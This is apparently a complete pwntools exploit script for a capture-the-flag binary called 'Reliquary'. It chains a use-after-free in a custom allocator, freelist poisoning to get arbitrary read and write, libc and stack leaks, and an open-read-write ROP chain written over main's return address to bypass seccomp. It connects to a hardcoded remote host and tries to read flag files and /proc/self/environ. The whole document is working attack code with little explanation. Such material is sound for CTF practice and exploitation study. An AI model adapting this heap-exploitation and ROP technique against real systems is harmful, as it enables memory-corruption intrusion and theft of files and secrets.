#!/usr/bin/env python3
# Reliquary -- UAF in custom slab allocator -> arbitrary R/W -> ORW ROP (seccomp jail)
#   local test :  ./rel.py local
#   remote     :  ./rel.py            (defaults below)   or   ./rel.py <host> <port>
# Keep the handout's `reliquary` and `libc.so.6` in the same folder.
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'

HERE   = os.path.dirname(os.path.abspath(__file__))
LIBC   = ELF(os.path.join(HERE, 'libc.so.6'), checksec=False)
elf    = ELF(os.path.join(HERE, 'reliquary'), checksec=False)
HOST, PORT = '20.207.193.56', 9101

# the flag often IS in the process env; /proc files are readable and need no guessing
FLAG_PATHS = ['/proc/self/environ', '/proc/self/cmdline',
              '/flag', 'flag', '/flag.txt', 'flag.txt', './flag',
              '/flag/flag', '/home/ctf/flag', '/app/flag', '/root/flag']

# static offsets from the PROVIDED libc 2.35 (confirmed identical to the server: leaks page-align)
OFF_READ      = LIBC.symbols['read']
OFF_ENVIRON   = LIBC.symbols['environ']
OFF_MAIN_RET  = 0x29d90          # retaddr pushed by __libc_start_call_main `call rax` -> main
G_POP_RDI     = 0x2a3e5          # pop rdi ; ret
G_POP_RSI     = 0x2be51          # pop rsi ; ret
G_POP_RDX_RBX = 0x90399          # pop rdx ; pop rbx ; ret
G_POP_RAX     = 0x45e40          # pop rax ; ret
G_SYSCALL     = 0x91206          # syscall ; ret
GOT_READ      = elf.got['read']  # PIE offset of read@got

def start():
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        return process(os.path.join(HERE, 'reliquary_patched'))
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT
    return remote(host, port)

def exploit(io, flag_path):
    ru = io.recvuntil
    def menu(c):        ru(b"> "); io.send(str(c).encode()+b"\n")
    def forge(l, d):
        menu(1); ru(b"max 48): "); io.send(str(l).encode()+b"\n")
        ru(b"relic bytes: "); io.send(d.ljust(l, b"\0")[:l])
        ru(b"forged relic #"); return int(ru(b"\n").strip())
    def inspect(i, n):  menu(2); ru(b"which: "); io.send(str(i).encode()+b"\n"); return io.recvn(n)
    def reforge(i, l, d):
        menu(3); ru(b"which: "); io.send(str(i).encode()+b"\n")
        ru(b"new bytes: "); io.send(d.ljust(l, b"\0")[:l]); ru(b"reforged")
    def discard(i):     menu(4); ru(b"which: "); io.send(str(i).encode()+b"\n"); ru(b"discarded")

    ru(b"world forgot.\n")

    # relic0 (leak) + relic1 (FS holder / re-aim handle)
    forge(0x30, b"A"*0x30)
    forge(0x30, b"\0"*0x30)

    # PIE leak: free relic0, UAF-read freed data slot's freelist next ptr
    discard(0)
    S0  = u64(inspect(0, 0x30)[:8]); pie = S0 - 0x40e0
    relics, SB, FS = pie+0x4040, pie+0x4140, pie+0x4170

    # freelist poison: install fake relic at relics[0] -> FS
    reforge(0, 0x30, p64(relics))
    forge(0x30, p64(FS)+p64(SB)+p64(0)*4)
    def reaim(t, n): reforge(1, 0x30, p64(0)+p64(n)+p64(t))
    def aread(t, n): reaim(t, n); return inspect(0, n)
    def awrite(t, d):
        reaim(t, len(d)); menu(3); ru(b"which: "); io.send(b"0\n")
        ru(b"new bytes: "); io.send(d); ru(b"reforged")

    # libc + stack leaks
    libc   = u64(aread(pie+GOT_READ, 8)) - OFF_READ
    stackp = u64(aread(libc+OFF_ENVIRON, 8))
    log.info("pie=%#x libc=%#x stack=%#x", pie, libc, stackp)

    # locate main's LIVE saved-ret: highest-address match of the ret value below environ
    RET = libc + OFF_MAIN_RET
    lo  = stackp - 0x1200
    win = aread(lo, 0x1200)          # below environ only -> all mapped
    cands = [lo+o for o in range(0, len(win)-8, 8) if u64(win[o:o+8]) == RET]
    if not cands:
        raise RuntimeError("main return address not found on stack")
    slot = max(cands)
    log.info("ret candidates=%d  using %#x (env-%#x)", len(cands), slot, stackp-slot)

    # ORW chain with a sentinel so we can tell "chain ran" from "open failed"
    prdi, prsi       = libc+G_POP_RDI, libc+G_POP_RSI
    prdx, prax, sysc = libc+G_POP_RDX_RBX, libc+G_POP_RAX, libc+G_SYSCALL
    buf, fname, sent = pie+0x5000, pie+0x6000, pie+0x6100
    N = 0x200
    awrite(sent,  b"=OUT=\n")
    awrite(fname, flag_path.encode()+b"\x00")
    AT_FDCWD = 0xffffffffffffff9c
    closes = b"".join(flat(prdi, fd, prax, 3, sysc) for fd in range(3, 10))  # free fd 3..9
    chain = flat(prdi, 1, prsi, sent, prdx, 6, 0, prax, 1, sysc)             # sentinel write(1,sent,6)
    chain += closes                                                         # -> openat will return fd 3
    chain += flat(
        prdi, AT_FDCWD, prsi, fname, prdx, 0, 0, prax, 257, sysc,  # openat(AT_FDCWD, path, 0) -> fd 3
        prdi, 3,        prsi, buf,   prdx, N, 0, prax, 0,   sysc,  # read(3, buf, N)
        prdi, 1,        prsi, buf,   prdx, N, 0, prax, 1,   sysc,  # write(1, buf, N)
        prax, 60, sysc,                                            # exit(0)
    )
    awrite(slot, chain)
    menu(5)
    ru(b"the doors close.\n")
    return io.recvall(timeout=4)

def main():
    for path in FLAG_PATHS:
        try:
            io = start(); out = exploit(io, path); io.close()
        except (EOFError, RuntimeError) as ex:
            log.warning("%s: %s", path, ex); continue
        ran  = b"=OUT=" in out
        body = out.split(b"=OUT=\n", 1)[1] if ran else out
        clean = body.replace(b"\x00", b" ").strip()
        if ran and clean:
            log.success("chain ran, data from %s:", path)
            print(clean.decode(errors='replace'))
            if b'flag{' in clean.lower() or b'ctf{' in clean.lower():
                return
        elif ran:
            log.info("chain ran but %s gave no data (open failed)", path)
        else:
            log.warning("sentinel missing for %s -- chain did not execute", path)

if __name__ == '__main__':
    main()
